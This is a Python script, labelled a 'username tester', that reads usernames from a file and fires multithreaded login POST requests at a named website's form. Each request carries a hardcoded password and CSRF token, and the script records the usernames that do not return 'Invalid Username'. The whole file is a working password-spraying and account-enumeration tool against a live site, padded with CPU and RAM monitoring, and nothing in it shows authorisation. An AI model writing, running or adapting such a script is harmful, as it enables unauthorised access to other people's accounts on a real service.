#!/usr/bin/env python3
"""
High-throughput username tester.
- Reads usernames from usernames.txt
- Posts each username to URL
- Uses 50% of logical CPU threads (ThreadPoolExecutor)
- Displays RAM/cores/threads before and after launching pool
- Writes successful usernames to result.txt (thread-safe)
"""

import os
import sys
import time
import math
import requests
import threading
from concurrent.futures import ThreadPoolExecutor, as_completed

# Optional: psutil gives nicer memory & physical-core info. Use if available.
try:
    import psutil
    PSUTIL = True
except Exception:
    PSUTIL = False

URL = "https://thewhatsappsms.com/all/process_form"
PASSWORD = "Shrddee@123"
CSRF = "b52fdf85ce7f7d0682ba90ecbd075ad0"
INPUT_FILE = "usernames.txt"
OUTPUT_FILE = "result.txt"
REQUEST_TIMEOUT = 15  # seconds
MAX_RETRIES = 1

lock = threading.Lock()

def human_bytes(n):
    for unit in ("B","KB","MB","GB","TB"):
        if n < 1024:
            return f"{n:.2f}{unit}"
        n /= 1024
    return f"{n:.2f}PB"

def get_system_stats():
    """Return a dict of system stats (safe if psutil missing)."""
    stats = {}
    # logical cores
    try:
        stats['logical_cores'] = os.cpu_count() or 1
    except Exception:
        stats['logical_cores'] = 1

    # physical cores (best-effort)
    if PSUTIL:
        try:
            stats['physical_cores'] = psutil.cpu_count(logical=False) or stats['logical_cores']
        except Exception:
            stats['physical_cores'] = stats['logical_cores']
    else:
        stats['physical_cores'] = stats['logical_cores']

    # total RAM and used/available
    if PSUTIL:
        vm = psutil.virtual_memory()
        stats['total_ram'] = vm.total
        stats['available_ram'] = vm.available
        stats['ram_percent'] = vm.percent
    else:
        # best-effort fallback using os.sysconf on unix
        try:
            if hasattr(os, 'sysconf'):
                pages = os.sysconf('SC_PHYS_PAGES')
                page_size = os.sysconf('SC_PAGE_SIZE')
                total = pages * page_size
                stats['total_ram'] = total
                stats['available_ram'] = None
                stats['ram_percent'] = None
            else:
                stats['total_ram'] = None
                stats['available_ram'] = None
                stats['ram_percent'] = None
        except Exception:
            stats['total_ram'] = None
            stats['available_ram'] = None
            stats['ram_percent'] = None

    return stats

def print_stats(prefix, stats, using_workers=None):
    lc = stats.get('logical_cores')
    pc = stats.get('physical_cores')
    tr = stats.get('total_ram')
    av = stats.get('available_ram')
    rp = stats.get('ram_percent')

    print(f"\n{prefix}")
    print(f"  Logical cores (threads): {lc}")
    print(f"  Physical cores: {pc}")
    if tr:
        print(f"  Total RAM: {human_bytes(tr)}")
    if av:
        print(f"  Available RAM: {human_bytes(av)}")
    if rp is not None:
        print(f"  RAM usage: {rp}%")
    if using_workers is not None:
        print(f"  Planned worker threads (50% of logical cores): {using_workers}")
    print("-" * 60)

def test_username(session, username):
    """Perform POST for a single username. Return True if success."""
    payload = {
        "email": username,
        "password": PASSWORD,
        "csrf_token_name": CSRF
    }
    try:
        resp = session.post(URL, data=payload, timeout=REQUEST_TIMEOUT, allow_redirects=True)
        text = resp.text or ""
        # Success heuristic: not seeing "Invalid Username"
        if "Invalid Username" in text:
            return False
        return True
    except requests.RequestException as e:
        # Could implement retries; keeping minimal for performance
        return False

def worker(username):
    """Thread worker wrapper to manage its own Session (better performance)."""
    # create a session per worker to reuse TCP connections
    with requests.Session() as s:
        ok = test_username(s, username)
    if ok:
        # thread-safe write
        with lock:
            with open(OUTPUT_FILE, "a") as out:
                out.write(username + "\n")
        print(f">>> username passed for ---> {username}")
    else:
        print(f">>> FAILED {username}")
    return ok

def main():
    # read input
    if not os.path.exists(INPUT_FILE):
        print(f"Input file '{INPUT_FILE}' not found. Place your usernames there (one per line).")
        sys.exit(1)

    with open(INPUT_FILE, "r", encoding="utf-8", errors="ignore") as f:
        lines = [l.strip() for l in f.read().splitlines() if l.strip()]

    total_tasks = len(lines)
    if total_tasks == 0:
        print("No usernames found in file.")
        sys.exit(0)

    # system stats
    stats = get_system_stats()
    logical = stats['logical_cores']
    # choose 50% of logical cores (round down, at least 1)
    planned_workers = max(1, logical // 2)

    # show initial stats
    print_stats("SYSTEM — resources available", stats, using_workers=planned_workers)

    # clear/prepare output file
    open(OUTPUT_FILE, "w").close()

    # Launch thread pool
    start_time = time.time()
    print(f"Launching ThreadPoolExecutor with {planned_workers} worker threads...")

    # show immediate usage (approx) after starting pool: we'll sample process mem & cpu
    with ThreadPoolExecutor(max_workers=planned_workers) as exe:
        # after pool created, sample process usage if psutil available
        if PSUTIL:
            proc = psutil.Process(os.getpid())
            mem = proc.memory_info().rss
            cpu_percent = psutil.cpu_percent(interval=0.1)
            print("\nRUNTIME SAMPLE (immediately after pool start):")
            print(f"  This process memory (RSS): {human_bytes(mem)}")
            print(f"  System CPU percent (short sample): {cpu_percent}%")
        else:
            print("\nRUNTIME SAMPLE: psutil not installed, skipping runtime process metrics.")

        # submit all tasks
        futures = {exe.submit(worker, uname): uname for uname in lines}

        # optional progress: iterate as they finish
        done = 0
        for fut in as_completed(futures):
            done += 1
            # result read to propagate exceptions if any
            try:
                fut.result()
            except Exception as e:
                with lock:
                    print(f"Worker raised exception for {futures[fut]}: {e}")

            # lightweight progress print every N
            if done % max(1, planned_workers*2) == 0 or done == total_tasks:
                elapsed = time.time() - start_time
                print(f"[progress] {done}/{total_tasks} done — {elapsed:.1f}s elapsed")

    total_elapsed = time.time() - start_time
    print(f"\nCompleted. Total time: {total_elapsed:.1f}s")
    print(f"Successful usernames saved to '{OUTPUT_FILE}'")

    # post-run stats
    if PSUTIL:
        stats2 = get_system_stats()
        proc = psutil.Process(os.getpid())
        mem = proc.memory_info().rss
        cpu_percent = psutil.cpu_percent(interval=0.1)
        print("\nPOST-RUN system sample:")
        print(f"  This process memory (RSS): {human_bytes(mem)}")
        print(f"  System CPU percent (short sample): {cpu_percent}%")
        print_stats("SYSTEM — post-run snapshot", stats2)
    else:
        print("\nPOST-RUN: psutil not installed — run `pip install psutil` for better runtime metrics.")

if __name__ == "__main__":
    main()


